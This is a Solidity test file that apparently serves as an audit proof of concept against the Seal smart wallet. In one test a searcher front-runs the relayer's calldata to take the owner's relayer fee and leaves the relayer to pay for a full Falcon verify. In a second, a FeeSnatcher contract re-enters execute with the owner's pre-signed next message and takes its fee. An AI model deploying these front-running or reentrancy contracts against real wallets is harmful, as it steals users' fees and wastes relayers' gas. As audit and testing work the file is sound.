// SPDX-License-Identifier: MIT
pragma solidity 0.8.36;

import {Base} from "../Base.t.sol";
import {Seal} from "../../src/seal/Seal.sol";
import {IPQVerifier} from "../../src/interfaces/IPQVerifier.sol";

/// Same forgeable test "signature" as MockPQVerifier (that weakness is NOT the finding), but
/// verify() burns ~1.5M gas first, like the planned ZKNox Falcon verifier (~1.4M-3.8M).
contract HeavyMockVerifier is IPQVerifier {
    bytes32 public immutable domain;

    constructor(string memory name) {
        domain = keccak256(bytes(name));
    }

    function sign(bytes memory publicKey, bytes memory message) public view returns (bytes memory) {
        return abi.encodePacked(keccak256(abi.encodePacked(domain, publicKey, message)), bytes8(0x5151515151515151));
    }

    function verify(bytes calldata publicKey, bytes calldata message, bytes calldata signature)
        external
        view
        returns (bool)
    {
        uint256 start = gasleft();
        bytes32 h;
        while (start - gasleft() < 1_500_000) h = keccak256(abi.encode(h));
        return keccak256(signature) == keccak256(sign(publicKey, message)) && h != bytes32(uint256(1));
    }
}

contract Bumper {
    uint256 public count;

    function bump() external {
        ++count;
    }
}

/// A contract the owner calls in message n. It holds the owner's already-broadcast message n+1
/// and re-enters execute with it, so it is msg.sender and collects message n+1's fee.
contract FeeSnatcher {
    Seal.Call[] internal next;
    uint256 internal deadline;
    uint256 internal fee;
    bytes internal pk;
    bytes internal sig;

    function load(Seal.Call[] memory calls, uint256 deadline_, uint256 fee_, bytes memory pk_, bytes memory sig_)
        external
    {
        for (uint256 i; i < calls.length; ++i) next.push(calls[i]);
        deadline = deadline_;
        fee = fee_;
        pk = pk_;
        sig = sig_;
    }

    function poke() external {
        Seal(payable(msg.sender)).execute(next, deadline, fee, pk, sig);
    }

    receive() external payable {}
}

contract RelayerFeeFrontrunPoC is Base {
    Seal seal;
    Bumper bumper;
    address searcher = makeAddr("searcher");
    uint256 constant FEE = 0.01 ether;

    function setUp() public override {
        super.setUp();
        // Swap the Falcon stand-in for one that costs what a real Falcon verify costs.
        HeavyMockVerifier heavy = new HeavyMockVerifier("falcon");
        vm.etch(address(falcon), address(heavy).code);
        seal = _aliceSeal();
        bumper = new Bumper();
        vm.deal(address(seal), 1 ether);
    }

    /// The owner signs message n with a fee "for the relayer" and gives it to the relayer, who
    /// broadcasts it. A searcher copies the calldata and lands first: the searcher gets the fee,
    /// and the relayer's transaction runs the full ~1.5M-gas verify against nonce n+1 and reverts.
    function test_frontRunnerTakesFee_relayerBurnsFullVerify() public {
        Seal.Call[] memory calls = _call(address(bumper), 0, abi.encodeCall(Bumper.bump, ()));
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;
        bytes memory sig = _signExec(seal, alicePk, calls, deadline, FEE);
        bytes memory txData = abi.encodeCall(Seal.execute, (calls, deadline, FEE, alicePk, sig));

        // 1) Searcher replays the relayer's pending calldata from its own address.
        vm.prank(searcher);
        (bool ok,) = address(seal).call(txData);
        assertTrue(ok, "copier's submission succeeds");
        assertEq(searcher.balance, FEE, "copier collected the owner's relayer fee");

        // 2) The honest relayer's transaction lands second.
        vm.prank(relayer);
        uint256 g0 = gasleft();
        (bool ok2, bytes memory ret) = address(seal).call(txData);
        uint256 burned = g0 - gasleft();
        emit log_named_uint("relayer gas burned on revert", burned);

        assertFalse(ok2);
        assertEq(bytes4(ret), Seal.BadSignature.selector, "caught only by the full verify");
        assertGt(burned, 1_400_000, "relayer paid a full Falcon verify for nothing");
        assertEq(relayer.balance, 0, "relayer earned nothing");

        // The holder is unaffected: the action ran once, the fee was paid once.
        assertEq(bumper.count(), 1);
        assertEq(seal.nonce(), 1);
        assertEq(address(seal).balance, 1 ether - FEE);
    }

    /// Variant: a target called in message n re-enters with the owner's already-signed message n+1
    /// (nonce is bumped before the calls run) and collects its fee.
    function test_reentrantTargetTakesNextFee() public {
        FeeSnatcher snatcher = new FeeSnatcher();
        uint256 deadline = vm.getBlockTimestamp() + 1 hours;

        // Message n+1: bump, fee 0.01 ETH "for the relayer". Signed for nonce 1 in advance.
        Seal.Call[] memory next = _call(address(bumper), 0, abi.encodeCall(Bumper.bump, ()));
        bytes memory nextSig = falcon.sign(alicePk, abi.encodePacked(seal.executeDigest(next, deadline, FEE, 1)));
        snatcher.load(next, deadline, FEE, alicePk, nextSig);

        // Message n: calls the snatcher, no fee.
        Seal.Call[] memory first = _call(address(snatcher), 0, abi.encodeCall(FeeSnatcher.poke, ()));
        _exec(seal, alicePk, first, 0);

        assertEq(address(snatcher).balance, FEE, "target took message n+1's fee");
        assertEq(bumper.count(), 1);
        assertEq(seal.nonce(), 2);

        // The relayer the owner gave message n+1 to now reverts after a full verify.
        vm.prank(relayer);
        (bool ok,) = address(seal).call(abi.encodeCall(Seal.execute, (next, deadline, FEE, alicePk, nextSig)));
        assertFalse(ok);
        assertEq(relayer.balance, 0);
    }
}
